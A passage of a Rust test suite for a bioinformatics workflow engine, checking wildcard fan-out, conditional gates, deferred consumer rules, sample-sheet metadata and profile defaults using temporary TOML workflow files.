    let workflow_path = dir.path().join("v296-pair.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "v296-pair"

        [[values]]
        name = "assembler"
        values = ["spades", "megahit"]

        [[pairs]]
        pair_id = "P1"
        experiment = "S1"
        control = "S2"

        [[rules]]
        name = "assemble"
        output_pattern = "results/{pair_id}/{assembler}/part.txt"
        shell = "scripts/build_all.sh"
        "#,
    )
    .unwrap();

    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();

    let names: Vec<&str> = config.rules.iter().map(|r| r.name.as_str()).collect();
    assert_eq!(names.len(), 2, "one instance per pair × value: {names:?}");
    let p1 = config
        .get_rule("assemble_assembler_spades_P1")
        .expect("P1×spades");
    assert_eq!(
        p1.output_pattern.as_deref(),
        Some("results/P1/spades/part.txt")
    );
    let p2 = config
        .get_rule("assemble_assembler_megahit_P1")
        .expect("P1×megahit");
    assert_eq!(
        p2.output_pattern.as_deref(),
        Some("results/P1/megahit/part.txt")
    );
}

#[test]
fn output_pattern_values_reference_respects_per_instance_when() {
    // The `when` gate applies to instances born from a pattern-only
    // values reference exactly as it does for shell-triggered fan-out:
    // non-matching combos never enter the plan.
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("v296-when.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "v296-when"

        [[values]]
        name = "assembler"
        values = ["spades", "megahit"]

        [[rules]]
        name = "assemble"
        output_pattern = "results/{assembler}/part.txt"
        when = "wildcard.assembler != 'megahit'"
        shell = "scripts/build_all.sh"
        "#,
    )
    .unwrap();

    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();

    let names: Vec<&str> = config.rules.iter().map(|r| r.name.as_str()).collect();
    assert_eq!(
        names,
        vec!["assemble_assembler_spades"],
        "megahit gated off: {names:?}"
    );
    assert_eq!(
        config
            .get_rule("assemble_assembler_spades")
            .and_then(|r| r.output_pattern.as_deref()),
        Some("results/spades/part.txt")
    );
}

#[test]
fn output_pattern_fully_bound_by_values_needs_no_discovery() {
    // Issue #296: once plan-time values fan-out has bound every wildcard,
    // the baked pattern is a static contract — runtime discovery has
    // nothing to enumerate and would only emit the spurious
    // "matched no files" warning. A pattern with a residual fresh
    // wildcard still needs discovery.
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("v296-bound.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "v296-bound"

        [[values]]
        name = "assembler"
        values = ["spades"]

        [[rules]]
        name = "assemble"
        output_pattern = "results/{assembler}/part.txt"
        shell = "scripts/build_all.sh"

        [[rules]]
        name = "assemble_fresh"
        output_pattern = "results/{assembler}/{part}.txt"
        shell = "scripts/build_all.sh"

        [[rules]]
        name = "assemble_dotted"
        output_pattern = "results/{assembler}/{values.other}/part.txt"
        shell = "scripts/build_all.sh"
        "#,
    )
    .unwrap();

    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();

    let spades = config
        .get_rule("assemble_assembler_spades")
        .expect("values instance");
    assert_eq!(
        spades.output_pattern.as_deref(),
        Some("results/spades/part.txt")
    );
    assert!(
        !config.output_pattern_needs_discovery(spades),
        "fully-bound pattern: nothing left to discover"
    );

    // A pattern whose wildcards are not all bound by fan-out sources
    // (here: a fresh wildcard the runtime must enumerate) keeps discovery.
    // Built by the real fan-out, not by hand: the values dimension bakes,
    // the fresh one survives.
    let fresh = config
        .get_rule("assemble_fresh_assembler_spades")
        .expect("fresh-wildcard instance");
    assert_eq!(
        fresh.output_pattern.as_deref(),
        Some("results/spades/{part}.txt")
    );
    assert!(config.output_pattern_needs_discovery(fresh));

    // A residual DOTTED token ({values.x}/{config.x}/{meta.x}) is invisible
    // to the wildcard extractor but still means "never baked" — discovery
    // (or at least its zero-match warning) must stay loud. `{values.other}`
    // has no table, so the fan-out leaves it untouched on the real
    // instance (a bound `{values.assembler}` would be baked away).
    let dotted = config
        .get_rule("assemble_dotted_assembler_spades")
        .expect("residual-dotted instance");
    assert_eq!(
        dotted.output_pattern.as_deref(),
        Some("results/spades/{values.other}/part.txt")
    );
    assert!(config.output_pattern_needs_discovery(dotted));
}

#[test]
fn output_pattern_deferred_consumer_own_values_respect_constraints() {
    // Plan-time parity, part 1: `wildcard_constraints` filter the projected
    // own-values combos exactly as they filter the plan-time fan-out — a
    // combo the static workflow would never create must not appear because
    // the rule happened to be deferred.
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("v296-constr.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "v296-constr"

        [wildcard_constraints]
        caller = "^(freebayes|bcftools)$"

        [[values]]
        name = "caller"
        values = ["freebayes", "bcftools", "deepvariant"]

        [[rules]]
        name = "assemble"
        output_pattern = "results/asm/{chunk}.txt"
        shell = "scripts/build_chunks.sh"

        [[rules]]
        name = "call"
        input = ["results/asm/{chunk}.txt"]
        output = ["vcfs/{caller}/{chunk}.vcf"]
        shell = "cp {input} {output}"
        "#,
    )
    .unwrap();

    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();

    let path = dir.path().join("results/asm/1.txt");
    std::fs::create_dir_all(path.parent().unwrap()).unwrap();
    std::fs::write(&path, "x").unwrap();
    let instance = config.get_rule("assemble").cloned().unwrap();
    let combos = config
        .discover_output_pattern_files(&instance, dir.path())
        .unwrap();
    config.contribute_output_pattern_domain("assemble", combos);

    let new_names = config.expand_output_pattern_consumers().unwrap();
    let mut sorted = new_names.clone();
    sorted.sort();
    assert_eq!(
        sorted,
        vec!["call_caller_bcftools_1", "call_caller_freebayes_1"],
        "deepvariant is constraint-filtered out of the projection"
    );
}

#[test]
fn output_pattern_deferred_consumer_expand_inputs_declared_variables_win() {
    // Plan-time parity, part 2: a declared `variables` reference in an
    // expand_inputs pattern keeps its cohort-gather semantics at runtime —
    // the deferred instance's own binding must not collapse the pattern to
    // a single file.
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("v296-declared.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "v296-declared"

        [config]
        all_parts = "1,2,3"

        [[rules]]
        name = "split"
        output_pattern = "results/chunks/{part}.txt"
        shell = "scripts/build_chunks.sh"

        [[rules]]
        name = "rollup"
        input = []
        expand_inputs = [
            { pattern = "results/chunks/{part}.txt", variables = { part = "config.all_parts" } }
        ]
        output = ["results/all.txt"]
        shell = "cat {input} > {output}"
        "#,
    )
    .unwrap();

    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();

    for part in ["1", "2", "3"] {
        let path = dir.path().join(format!("results/chunks/{part}.txt"));
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(&path, part).unwrap();
    }
    let instance = config.get_rule("split").cloned().unwrap();
    let combos = config
        .discover_output_pattern_files(&instance, dir.path())
        .unwrap();
    config.contribute_output_pattern_domain("split", combos);

    let new_names = config.expand_output_pattern_consumers().unwrap();
    assert_eq!(new_names.len(), 3);
    let r = config.get_rule("rollup_1").expect("instance");
    assert_eq!(
        r.input.to_vec(),
        vec![
            "results/chunks/1.txt",
            "results/chunks/2.txt",
            "results/chunks/3.txt"
        ],
        "the declared config-parts gather survives runtime instantiation"
    );
}

#[test]
fn output_pattern_values_and_fresh_wildcards_compose_end_to_end() {
    // Mixed pattern: the values dimension fans out at PLAN time (baked per
    // instance) while the fresh wildcard stays runtime-discovered per
    // instance. The domain union across producer instances feeds the
    // deferred consumer with BOTH bindings.
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("v296-mixed.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "v296-mixed"

        [[values]]
        name = "assembler"
        values = ["spades", "megahit"]

        [[rules]]
        name = "assemble"
        output_pattern = "results/{assembler}/{chunk}.txt"
        shell = "scripts/build_all.sh"

        [[rules]]
        name = "collect"
        input = ["results/{assembler}/{chunk}.txt"]
        output = ["out/{assembler}_{chunk}.txt"]
        shell = "cat {input} > {output}"
        "#,
    )
    .unwrap();

    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();

    // Registration: only the fresh wildcard is claimed; the values
    // wildcard is plan-time bound.
    assert_eq!(
        config
            .output_pattern_producers
            .get("chunk")
            .map(String::as_str),
        Some("assemble")
    );
    // Per-value instances with the values wildcard baked, the fresh one
    // intact, and the deferred consumer still pending.
    assert_eq!(
        config
            .get_rule("assemble_assembler_spades")
            .and_then(|r| r.output_pattern.as_deref()),
        Some("results/spades/{chunk}.txt")
    );
    assert_eq!(
        config
            .get_rule("assemble_assembler_megahit")
            .and_then(|r| r.output_pattern.as_deref()),
        Some("results/megahit/{chunk}.txt")
    );
    assert!(config.get_rule("collect").is_none());
    assert_eq!(config.pending_output_pattern.len(), 1);

    // The producer instances complete: each discovers its own slice, with
    // the values binding merged into every discovered combo.
    for (assembler, chunks) in [("spades", &["1", "2"][..]), ("megahit", &["1"][..])] {
        let path = dir.path().join(format!("results/{assembler}"));
        std::fs::create_dir_all(&path).unwrap();
        for chunk in chunks {
            std::fs::write(path.join(format!("{chunk}.txt")), chunk).unwrap();
        }
        let instance = config
            .get_rule(&format!("assemble_assembler_{assembler}"))
            .cloned()
            .unwrap();
        let combos = config
            .discover_output_pattern_files(&instance, dir.path())
            .unwrap();
        assert_eq!(combos.len(), chunks.len());
        for combo in &combos {
            assert_eq!(
                combo.get("assembler").map(String::as_str),
                Some(assembler),
                "values binding merged into the discovered combo"
            );
        }
        config.contribute_output_pattern_domain("assemble", combos);
    }

    // Consumers instantiate per (values × discovered) combo with both
    // bindings baked.
    let new_names = config.expand_output_pattern_consumers().unwrap();
    let mut sorted = new_names.clone();
    sorted.sort();
    assert_eq!(
        sorted,
        vec!["collect_megahit_1", "collect_spades_1", "collect_spades_2"]
    );
    let c = config.get_rule("collect_spades_1").expect("spades_1");
    assert_eq!(c.input.to_vec(), vec!["results/spades/1.txt"]);
    assert_eq!(c.output.to_vec(), vec!["out/spades_1.txt"]);
}

#[test]
fn output_pattern_deferred_consumer_projects_own_values_dimension() {
    // Follow-up to #296: a deferred consumer's OWN `[[values]]` dimension
    // must survive runtime instantiation. The template skips plan-time
    // fan-out (the fresh-wildcard deferral runs first), so the projection
    // happens here — one instance per (own value × discovered combo),
    // with both bindings baked and `expansion_values` recorded. Tables
    // already bound by the producer's domain (shared wildcards) ride the
    // combos instead of projecting a contradictory second copy.
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("v296-own.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "v296-own"

        [[values]]
        name = "caller"
        values = ["freebayes", "bcftools"]

        [[rules]]
        name = "assemble"
        output_pattern = "results/asm/{chunk}.txt"
        shell = "scripts/build_chunks.sh"

        [[rules]]
        name = "call"
        input = ["results/asm/{chunk}.txt"]
        output = ["vcfs/{caller}/{chunk}.vcf"]
        when = "wildcard.caller != 'bcftools'"
        shell = "cp {input} {output}"
        "#,
    )
    .unwrap();

    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();
    assert_eq!(config.pending_output_pattern.len(), 1);

    for chunk in ["1", "2"] {
        let path = dir.path().join(format!("results/asm/{chunk}.txt"));
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(&path, chunk).unwrap();
    }
    let instance = config.get_rule("assemble").cloned().unwrap();
    let combos = config
        .discover_output_pattern_files(&instance, dir.path())
        .unwrap();
    assert_eq!(combos.len(), 2);
    config.contribute_output_pattern_domain("assemble", combos);

    let new_names = config.expand_output_pattern_consumers().unwrap();
    let mut sorted = new_names.clone();
    sorted.sort();
    assert_eq!(
        sorted,
        vec!["call_caller_freebayes_1", "call_caller_freebayes_2"],
        "one instance per surviving own value × discovered chunk — \
         the bcftools combos are gated off at instantiation, exactly as \
         the plan-time values fan-out would have dropped them"
    );
    assert!(config.get_rule("call_caller_bcftools_1").is_none());
    let fb = config
        .get_rule("call_caller_freebayes_1")
        .expect("instance");
    assert_eq!(fb.input.to_vec(), vec!["results/asm/1.txt"]);
    assert_eq!(fb.output.to_vec(), vec!["vcfs/freebayes/1.vcf"]);
    assert_eq!(
        config
            .expansion_values
            .get("call_caller_freebayes_1")
            .and_then(|v| v.get("caller").map(String::as_str)),
        Some("freebayes"),
        "the projected binding is recorded for downstream attribution"
    );
    // Survivors carry the per-instance `when` baked from the MERGED combo
    // (own values + producer domain) for the execution-time re-check.
    assert_eq!(fb.when.as_deref(), Some("'freebayes' != 'bcftools'"));
    assert!(config.pending_output_pattern.is_empty());
}

#[test]
fn output_pattern_deferred_consumer_expand_inputs_materialize() {
    // A deferred consumer that gathers via `expand_inputs` must get its
    // patterns materialized into concrete inputs at instantiation — the
    // plan-time pass never touches deferred templates, so without this
    // the instance runs with an empty input.
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("v296-gather.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "v296-gather"

        [[rules]]
        name = "split"
        output_pattern = "results/chunks/{part}.txt"
        shell = "scripts/build_chunks.sh"

        [[rules]]
        name = "rollup"
        input = []
        expand_inputs = [{ pattern = "results/chunks/{part}.txt", variables = {} }]
        output = ["results/all.txt"]
        shell = "cat {input} > {output}"
        "#,
    )
    .unwrap();

    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();
    assert_eq!(config.pending_output_pattern.len(), 1);

    for part in ["1", "2", "3"] {
        let path = dir.path().join(format!("results/chunks/{part}.txt"));
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(&path, part).unwrap();
    }
    let instance = config.get_rule("split").cloned().unwrap();
    let combos = config
        .discover_output_pattern_files(&instance, dir.path())
        .unwrap();
    config.contribute_output_pattern_domain("split", combos);

    let new_names = config.expand_output_pattern_consumers().unwrap();
    assert_eq!(
        new_names,
        vec!["rollup_1", "rollup_2", "rollup_3"],
        "no own values dimension: identity naming, one instance per combo"
    );
    let r = config.get_rule("rollup_1").expect("instance");
    assert_eq!(
        r.input.to_vec(),
        vec!["results/chunks/1.txt"],
        "expand_inputs materialized into the runtime instance's input"
    );
}

// ── Issue #283: long-read dimension in sheet mode ──────────────────────────

#[test]
fn sample_groups_sheet_columns_become_metadata() {
    // Extra TSV/CSV columns in a sample_groups_file map into group metadata,
    // so a `reads_layout` column fans out as `{reads_layout}` in paths and
    // `wildcard.reads_layout` in `when` (issue #283).
    let dir = tempfile::tempdir().unwrap();
    let sheet = dir.path().join("groups.tsv");
    std::fs::write(
        &sheet,
        "name\tsamples\treads_layout\tlong_reads\n\
         short\tSR1,SR2\tpe\t\n\
         long\tLR1\tont\treads/flowcell1.fq.gz;reads/flowcell2.fq.gz\n",
    )
    .unwrap();

    let wf = dir.path().join("lr.oxoflow");
    std::fs::write(
        &wf,
        r#"
        [workflow]
        name = "lr"
        version = "1.0.0"
        sample_groups_file = "groups.tsv"

        [[rules]]
        name = "assemble"
        input = ["{long_reads}"]
        output = ["asm/{group}_{sample}/assembly.fa"]
        when = "wildcard.reads_layout == 'ont' || wildcard.reads_layout == 'pacbio'"
        shell = "flye --nano-raw {input} --out-dir {output[0]}"

        [[rules]]
        name = "qc"
        input = ["raw/{sample}_R1.fastq.gz"]
        output = ["qc/{sample}.txt"]
        when = "wildcard.reads_layout != 'ont' && wildcard.reads_layout != 'pacbio'"
        shell = "fastqc {input} -o {output[0]}"
        "#,
    )
    .unwrap();

    let mut config = WorkflowConfig::from_file(&wf).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();

    // Sheet columns landed in group metadata (multi-file cell normalized
    // to space-joined).
    let long_group = config
        .sample_groups
        .iter()
        .find(|g| g.name == "long")
        .expect("long group");
    assert_eq!(
        long_group.metadata.get("long_reads").map(String::as_str),
        Some("reads/flowcell1.fq.gz reads/flowcell2.fq.gz")
    );

    // Fan-out gates: only the ont row assembled, only pe rows qc'd.
    let names: Vec<&str> = config.rules.iter().map(|r| r.name.as_str()).collect();
    assert!(
        names.iter().any(|n| n.starts_with("assemble_long_LR1")),
        "assemble instance missing: {names:?}"
    );
    assert!(
        !names.iter().any(|n| n.starts_with("assemble_short")),
        "short rows must not assemble: {names:?}"
    );
    assert!(names.iter().any(|n| n.starts_with("qc_short_SR1")));
    assert!(!names.iter().any(|n| n.starts_with("qc_long_")));

    // The multi-file cell splices verbatim: ONE input-list element carrying
    // both paths (space-joined) — shell `{input}` rendering joins list
    // elements, so `flye --nano-raw {input}` still receives both tokens
    // (the oxo-flow-varlo#8 multi-file pattern).
    let assemble = config
        .rules
        .iter()
        .find(|r| r.name.starts_with("assemble_long"))
        .unwrap();
    assert_eq!(
        assemble.input.to_vec(),
        vec!["reads/flowcell1.fq.gz reads/flowcell2.fq.gz".to_string()],
        "multi-file cell must splice as one verbatim element: {:?}",
        assemble.input
    );
    assert!(
        assemble
            .shell
            .as_deref()
            .unwrap_or_default()
            .contains("{input}"),
        "shell template keeps the {{input}} placeholder for join-at-render"
    );
    // Per-instance bindings carry the sheet values (substitution floor).
    let bindings = config.instance_bindings(assemble.name.as_str());
    assert_eq!(
        bindings.get("reads_layout").map(String::as_str),
        Some("ont")
    );
    assert_eq!(bindings.get("sample").map(String::as_str), Some("LR1"));
}

#[test]
fn sample_groups_sheet_reserved_column_is_rejected() {
    // A `sample` column would override the engine's `{sample}` binding
    // (metadata keys insert last in the combo) — rejected at parse.
    let dir = tempfile::tempdir().unwrap();
    let sheet = dir.path().join("groups.tsv");
    std::fs::write(&sheet, "name\tsamples\tsample\nbad\tS1\tS1\n").unwrap();

    let wf = dir.path().join("bad.oxoflow");
    std::fs::write(
        &wf,
        r#"
        [workflow]
        name = "bad"
        version = "1.0.0"
        sample_groups_file = "groups.tsv"
        "#,
    )
    .unwrap();
    let err = WorkflowConfig::from_file(&wf).unwrap_err().to_string();
    assert!(
        err.contains("reserved"),
        "expected reserved-column error, got: {err}"
    );
}

#[test]
fn sample_groups_reads_layout_value_is_validated() {
    // An unrecognized reads_layout value is a typo that would silently
    // close every when gate — plan-time error naming the accepted set.
    let toml = r#"
        [workflow]
        name = ""
        version = "1.0.0"

        [[sample_groups]]
        name = "cohort"
        samples = ["S1"]
        [sample_groups.metadata]
        reads_layout = "nanopore"

        [[rules]]
        name = "assemble"
        input = ["{long_reads}"]
        output = ["asm/{sample}.fa"]
        shell = "touch {output}"
    "#;
    let err = WorkflowConfig::parse(toml).unwrap_err().to_string();
    assert!(
        err.contains("reads_layout") && err.contains("ont"),
        "expected reads_layout validation error, got: {err}"
    );

    // The accepted vocabulary passes.
    let ok = toml.replace("\"\"", "\"ok\"").replace("nanopore", "ont");
    WorkflowConfig::parse(&ok).unwrap();
}

#[test]
fn sample_groups_csv_sheet_columns_work_too() {
    // The CSV path maps extra columns identically to TSV.
    let dir = tempfile::tempdir().unwrap();
    let sheet = dir.path().join("groups.csv");
    std::fs::write(
        &sheet,
        "name,samples,reads_layout\nshort,SR1,pe\nlong,LR1,pacbio\n",
    )
    .unwrap();

    let wf = dir.path().join("csv.oxoflow");
    std::fs::write(
        &wf,
        r#"
        [workflow]
        name = "csv"
        version = "1.0.0"
        sample_groups_file = "groups.csv"

        [[rules]]
        name = "assemble"
        input = ["raw/{sample}.fq"]
        output = ["asm/{sample}.fa"]
        when = "wildcard.reads_layout == 'pacbio'"
        shell = "touch {output}"
        "#,
    )
    .unwrap();

    let mut config = WorkflowConfig::from_file(&wf).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();
    let names: Vec<&str> = config.rules.iter().map(|r| r.name.as_str()).collect();
    assert!(names.iter().any(|n| n.starts_with("assemble_long_LR1")));
    assert!(!names.iter().any(|n| n.starts_with("assemble_short")));
}

#[test]
fn sample_groups_sheet_missing_column_error_carries_schema_hint() {
    // issue #430: a missing 'name' or 'samples' column is the most common
    // first-contact failure — the error must teach the schema contract
    // (required columns, CSV quoting for comma-joined samples, resolution
    // base for relative sheet paths).
    let dir = tempfile::tempdir().unwrap();

    // Missing 'samples' column (TSV).
    let bad_tsv = dir.path().join("no_samples.tsv");
    std::fs::write(&bad_tsv, "name\tcondition\ncohort\tcase\n").unwrap();
    let err = SampleGroup::load_from_file(&bad_tsv)
        .unwrap_err()
        .to_string();
    assert!(
        err.contains("missing 'samples' column"),
        "expected missing-samples error, got: {err}"
    );
    assert!(
        err.contains("'name' (group name) and 'samples' (sample IDs)")
            && err.contains("quoted")
            && err.contains("workflow directory"),
        "missing-column error must carry the schema hint, got: {err}"
    );

    // Missing 'name' column (CSV, unquoted comma-joined samples).
    let bad_csv = dir.path().join("no_name.csv");
    std::fs::write(&bad_csv, "samples,condition\nS1,S2,case\n").unwrap();
    let err = SampleGroup::load_from_file(&bad_csv)
        .unwrap_err()
        .to_string();
    assert!(
        err.contains("missing 'name' column"),
        "expected missing-name error, got: {err}"
    );
    assert!(
        err.contains("quoted"),
        "CSV hint must mention quoting comma-joined samples, got: {err}"
    );

    // The documented quoting form actually works: one row, two samples.
    let good_csv = dir.path().join("quoted.csv");
    std::fs::write(&good_csv, "name,samples\ncohort,\"S1,S2\"\n").unwrap();
    let groups = SampleGroup::load_from_file(&good_csv).unwrap();
    assert_eq!(groups.len(), 1);
    assert_eq!(groups[0].name, "cohort");
    assert_eq!(groups[0].samples, vec!["S1".to_string(), "S2".to_string()]);
}

// ---------------------------------------------------------------------------
// Audit remediation: deferred-consumer name collisions, profile defaults,
// glob `**`, transform combine output, {meta.} in output_pattern, sample
// selection on pairs-only workflows, duplicate sample owners.
// ---------------------------------------------------------------------------

#[test]
fn output_pattern_consumer_colliding_sanitized_names_is_an_error() {
    // Two distinct producer-domain values can sanitize to ONE instance name
    // ('A-1' and 'A_1' both render 'A_1'). Treating the second as an
    // idempotent re-instantiation silently dropped a whole domain value
    // while the run still reported success; it must be a hard plan-time
    // error naming both values.
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("collide.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "collide"

        [[rules]]
        name = "split"
        output_pattern = "results/{part}.txt"
        shell = "scripts/build_chunks.sh"

        [[rules]]
        name = "collect"
        input = ["results/{part}.txt"]
        output = ["out/{part}.txt"]
        shell = "cat {input} > {output}"
        "#,
    )
    .unwrap();

    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();

    for part in ["A-1", "A_1"] {
        let path = dir.path().join(format!("results/{part}.txt"));
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(&path, "x").unwrap();
    }
    let instance = config.get_rule("split").cloned().unwrap();
    let combos = config
        .discover_output_pattern_files(&instance, dir.path())
        .unwrap();
    assert_eq!(combos.len(), 2, "both domain values discovered");
    config.contribute_output_pattern_domain("split", combos);

    let err = config
        .expand_output_pattern_consumers()
        .expect_err("colliding sanitized names must not be silently dropped");
    let message = err.to_string();
    assert!(message.contains("A-1"), "names the first value: {message}");
    assert!(message.contains("A_1"), "names the second value: {message}");
    assert!(
        message.contains("collect_A_1"),
        "names the colliding instance: {message}"
    );
    // A failed expansion must restore the pending consumer set, otherwise
    // a producer whose discovery scan fails loses its attributed consumers
    // (`pending_output_pattern_consumers_of` reads this field).
    assert_eq!(
        config.pending_output_pattern_consumers_of("split"),
        vec!["collect".to_string()],
        "failed expansion must keep deferred consumers attributable"
    );
    // The restored set is retryable and stays attributable after a second
    // failure (the partially expanded instance must not corrupt the index).
    let err2 = config
        .expand_output_pattern_consumers()
        .expect_err("collision must remain an error on retry");
    assert!(err2.to_string().contains("collect_A_1"));
    assert_eq!(
        config.pending_output_pattern_consumers_of("split"),
        vec!["collect".to_string()],
        "pending consumers stay attributable after repeated failure"
    );
}

#[test]
fn output_pattern_consumer_reinstantiates_same_combo_idempotently() {
    // The counterpart of the collision guard: re-instantiating the SAME
    // combo (checkpoint re-entry replays the pending set) stays a no-op.
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("idem.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "idem"

        [[rules]]
        name = "split"
        output_pattern = "results/{part}.txt"
        shell = "scripts/build_chunks.sh"

        [[rules]]
        name = "collect"
        input = ["results/{part}.txt"]
        output = ["out/{part}.txt"]
        shell = "cat {input} > {output}"
        "#,
    )
    .unwrap();

    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();
    let path = dir.path().join("results/1.txt");
    std::fs::create_dir_all(path.parent().unwrap()).unwrap();
    std::fs::write(&path, "x").unwrap();
    let instance = config.get_rule("split").cloned().unwrap();
    let combos = config
        .discover_output_pattern_files(&instance, dir.path())
        .unwrap();
    config.contribute_output_pattern_domain("split", combos);

    assert_eq!(
        config.expand_output_pattern_consumers().unwrap(),
        vec!["collect_1"]
    );
    // Same combo replayed (checkpoint re-entry re-adds the template to the
    // pending set): idempotent, no error, no duplicate instance.
    let rules_before = config.rules.len();
    let consumer_template = config
        .rule_templates
        .iter()
        .find(|r| r.name == "collect")
        .cloned()
        .expect("consumer template");
    config.pending_output_pattern.push(consumer_template);
    assert!(
        config.expand_output_pattern_consumers().unwrap().is_empty(),
        "the same combo re-instantiates nothing"
    );
    assert_eq!(config.rules.len(), rules_before);
}

#[test]
fn merge_profile_defaults_carries_shell_prelude_and_time_limit() {
    // The profile [defaults] merge copied only threads/memory/environment,
    // so a profile setting the documented shell_prelude/time_limit keys was
    // silently ignored.
    let toml = r#"
        [workflow]
        name = "test"
        version = "1.0.0"

        [[rules]]
        name = "step1"
        shell = "echo hi"
    "#;

    // fill mode: unset workflow defaults take the profile's values.
    let mut config = WorkflowConfig::parse(toml).unwrap();
    let profile: toml::Value = toml::from_str(
        r#"
        [defaults]
        shell_prelude = "set -euo pipefail"
        time_limit = "48h"
        "#,
    )
    .unwrap();
    config.merge_profile(&profile).unwrap();
    config.apply_defaults();
    assert_eq!(
        config.defaults.shell_prelude.as_deref(),
        Some("set -euo pipefail")
    );
    assert_eq!(config.defaults.time_limit.as_deref(), Some("48h"));
    assert_eq!(
        config.rules[0].resources.time_limit.as_deref(),
        Some("48h"),
        "the profile time_limit reaches the rule resources"
    );

    // fill mode: a workflow value wins.
    let toml_own = toml.replace(
        "[[rules]]",
        "[defaults]\nshell_prelude = \"set -e\"\ntime_limit = \"2h\"\n\n[[rules]]",
    );
    let mut config = WorkflowConfig::parse(&toml_own).unwrap();
    config.merge_profile(&profile).unwrap();
    assert_eq!(config.defaults.shell_prelude.as_deref(), Some("set -e"));
    assert_eq!(config.defaults.time_limit.as_deref(), Some("2h"));

    // override mode: the profile replaces both.
    let toml_override = toml.replace(
        "version = \"1.0.0\"",
        "version = \"1.0.0\"\nprofile_mode = \"override\"",
    );
    let mut config = WorkflowConfig::parse(&toml_override).unwrap();
    config.merge_profile(&profile).unwrap();
    assert_eq!(
        config.defaults.shell_prelude.as_deref(),
        Some("set -euo pipefail")
    );
    assert_eq!(config.defaults.time_limit.as_deref(), Some("48h"));

    // override mode with a workflow value: the profile still wins.
    let toml_override_own = toml_own.replace(
        "version = \"1.0.0\"",
        "version = \"1.0.0\"\nprofile_mode = \"override\"",
    );
    let mut config = WorkflowConfig::parse(&toml_override_own).unwrap();
    config.merge_profile(&profile).unwrap();
    assert_eq!(
        config.defaults.shell_prelude.as_deref(),
        Some("set -euo pipefail")
    );
    assert_eq!(config.defaults.time_limit.as_deref(), Some("48h"));
}

#[test]
fn input_groups_double_star_pattern_groups_across_nested_dirs() {
    // `**` (issue #1013 O4) recurses across path segments: the pattern
    // groups every fq of a sample at any depth under raw/. The rule fans
    // out per group key exactly like the flat-pattern fan-out.
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("doublestar.oxoflow");
    for (sample, lanes) in [("S1", vec!["L1", "L2"]), ("S2", vec!["L1"])] {
        for lane in lanes {
            let path = dir.path().join(format!("raw/{sample}/lanes/{lane}.fq"));
            std::fs::create_dir_all(path.parent().unwrap()).unwrap();
            std::fs::write(&path, format!("{sample}-{lane}")).unwrap();
        }
    }
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "doublestar"

        [[rules]]
        name = "lanemerge"
        input_groups = [
            { pattern = "raw/{sample}/**.fq", group_by = "sample" }
        ]
        output = ["merged/{sample}.fq"]
        shell = "cat {input} > {output}"
        "#,
    )
    .unwrap();

    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    config.expand_wildcards().expect("** patterns now expand");

    let names: Vec<&str> = config.rules.iter().map(|r| r.name.as_str()).collect();
    assert_eq!(names, ["lanemerge_S1", "lanemerge_S2"]);

    let s1 = config
        .rules
        .iter()
        .find(|r| r.name == "lanemerge_S1")
        .expect("S1 instance");
    assert_eq!(
        s1.input.to_vec(),
        vec![
            "raw/S1/lanes/L1.fq".to_string(),
            "raw/S1/lanes/L2.fq".to_string()
        ],
        "nested files group under their sample, sorted"
    );
    let s2 = config
        .rules
        .iter()
        .find(|r| r.name == "lanemerge_S2")
        .expect("S2 instance");
    assert_eq!(s2.input.to_vec(), vec!["raw/S2/lanes/L1.fq"]);
}

#[test]
fn transform_combine_rejects_split_var_in_output() {
    // The combine stage is one rule with one merged output: cloning the
    // declared output verbatim left a literal `{chr}` the executor could
